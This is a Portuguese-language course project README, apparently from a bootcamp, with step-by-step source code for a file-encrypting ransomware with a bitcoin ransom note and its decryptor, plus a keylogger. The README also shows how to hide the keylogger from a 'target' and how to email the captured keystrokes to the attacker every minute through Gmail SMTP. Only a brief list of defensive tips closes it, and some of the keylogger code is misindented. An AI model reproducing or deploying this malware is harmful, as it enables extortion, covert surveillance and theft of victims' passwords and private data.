# CiberSant-Dio-Ranso+Key

CRIANDO UM MALWARE DE CRIPTOGRAFIA

1 - Usando VsCode para criar o ambiente de desevolvimento.
1.1 - Crie um pasta e a nomeie como malware.
1.2 - Clique com botao direito nela e abra com o vscode.
1.3 - Dentro da pasta raiz, crie uma sub-pasta com nome test_files.
1.4 - Dentro dessa sub-pasta, crie dois aquivos com os seguintes conteudos:

a) - data_secret.txt

area51 senha roswell
comprovante de pagamento - adelio bispo
senha conta alexandre de morais - 1234@
Acesso aos dados secretos!

b) - password.txt

Senha1: DIO_2026@hackers!@#

1.5 - Abra o terminal do projeto e instale o seguinte pacote de criptografia do Python, digitando:

pip install cryptography

1.6 - Dentro da pasta raiz, crie um aquivo chamado ransoware.py, com o seguinte codigo:
Obs:Esse arquivo sera o responsavel por realizar a criptografia.

from cryptography.fernet import Fernet 
import os

#1. Gerar uma chave de criptografia e salvar.

def gerar_chave():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. Carregar a chave salva

def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um unico arquivo

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_encriptados = f.encrypt(dados)
        with open(arquivo, "wb") as file:
            file.write(dados_encriptados)

#4. Encontrar arquivos para criptografar

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. Mensagem de resgate

def criar_mensagem_resgate():
    with open("leia isso.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin e comprovante, para endereço X\n")
        f.write("Depois do pagamento, enviaremos a chave para vc descriptografar seus dados\n")

#6. Execução principal

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Aquivos Criptografados!") 

if __name__=="__main__":
    main()   


1.7 - Crie tambem na pasta raiz o arquivo leia_isso.txt, com o sequinte conteudo:

Seus arquivos foram criptografados!
Envie 1 bitcoin e comprovante, para endereco X
Depois do pagamento, enviaremos a chave para vc descriptografar seus dados

1.8 - No terminal, rode o seguinte comando:

py .\ransoware.py

Obs:Verifique que dentro do projeto uma cheve criptografica foi criada, e que seus arquivos secretos agora estao criptografados.

1.9 - Agora para descriptografar os dados, crie na pasta raiz o arquivo descriptografar.py, com o seguinte conteudo:

from cryptography.fernet import Fernet
import os

#1. descriptografar

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

#2. Encontrar arquivos para criptografar

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista 

#3. Execução principal

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Aquivos descriptografados! Seus arquivos foram restaurados") 

if __name__=="__main__":
    main()        

1.10 - Agora rode no terminal o comando:

py .\descriptografar.py

Obs:E verifique que seus arquivos foram restaurados.

=======================================================================

CRIANDO UM KEYLOGGER DE CAPTURA DO TECLADO

2 - Usando VsCode para criar o ambiente de desevolvimento.
2.1 - Crie um pasta e a nomeie como keylogger.
2.2 - Clique com botao direito nela e abra com o vscode.
2.3 - Dentro da pasta raiz crie um arquivo keylogger.py, com o seguinte conteudo:

from pynput import keyboard

#1. Teclas a serem ignoradas na captura.

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

#2. Função de captura das teclas digitadas.

def on_press(key):
    try:
    
    #2.1. se for uma tecla normal(letra, numero, simbolo).
    
        with open('log.txt', 'a', encoding='utf-8') as f:
            f.write(key.char)
            
    #2.2. se for uma exceção as teclas acima.
    
    except AttributeError:
        with open('log.txt', 'a', encoding='utf-8') as f:
            if key == keyboard.Key.space:
                f.write(' ')
            elif key == keyboard.Key.enter:
                f.write('\n')
            elif key == keyboard.Key.tab:
                f.write('\t')
            elif key == keyboard.Key.backspace:
                f.write(' ')
            elif key == keyboard.Key.esc:
                f.write('[ESC]')
            elif key in IGNORAR:
                pass
            else:
                f.write(f'[{key}]') 
                                              
#3. Codigo principal

        with keyboard.Listener(on_press=on_press) as listener:
               listener.join()

2.4 - No terminal do projeto, rode o comando:

py .\keylogger.py

Obs: Abra um app qualquer digite algo, observe agora que foi criada no projeto uma pasta log.txt com seu conteudo sem a captura do que voce digitou.

2.5 - Afim de esconder seu keylogger da vista do alvo, voce pode coloca-lo para rodar em segundo plano com o seguinte comando:

ren .\keylogger.py .\keylogger.pyw

Obs: Agora que seu keylogger esta oculto e fazendo a captura do teclado do alvo, seria bom enviar esse dados coletados remotamente para o atacante.

2.6 - Crie na pasta raiz um arquivo keylogger_email.py, com o seguinte codigo: 

from pynput import keyboard
import smtplib 
from email.mime.text import MIMEText
from threading import Timer
log=''

#2. crie um email de teste e configure na sua conta toda a autenticação em dois fatores.

EMAIL_ORIGEM = 'testmail@gmail.com'
EMAIL_DESTINO = 'testmail@gmail.com'
SENHA_EMAIL = '1q2w3e!Q@W#E'

def enviar_email():
    global log
    if log:
        msg = MIMEText(log) 
        msg['SUBJECT'] = 'Dados capturados pelo keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print('Erro ao enviar', e)

        log = ''  

    Timer(60, enviar_email).start()

    def on_press(key):
        global log
        try:
            log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                log += ' '
            elif key == keyboard.Key.enter:
                log += '\n'
            elif key == keyboard.Key.backspace:
                log+= '[<]'      
            else:
                pass

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
    enviar_email()

2.7 - No terminal rode o comando:

py .\keylogger_email.py 

Obs:Abra um app, digite algo, e verifique que a cada 1 minuto, como configurado no Timer, um email lhe sera enviado com as capturas feitas pelo keylogger.

=======================================================================

COMO SE PROTEGER:

1 - Manter sempre os sistemas, apps e dispositivos de redes atualizados.
2 -Ter um bom antivirus(Anti Malware + Anti Pishing).
3 - Sistemas de prevenção de intrusões (IPS), soluções de detecção e resposta (EDR/NDR) e firewalls de próxima geração (NGFW).
4 - Fazer sempre Backups dos arquivos(Se possivel manter ao menos 1 em local isolado e seguro).
5 - Treinamento e consientização constante das equipes e usuarios, afim de torna-los menos sucetiveis a ataques de engenharia social.
6 - No caso dos estudantes e profissionais de segurança da informação, utilizar sempre nos testes e estudos, ambientes isoladose controlados.
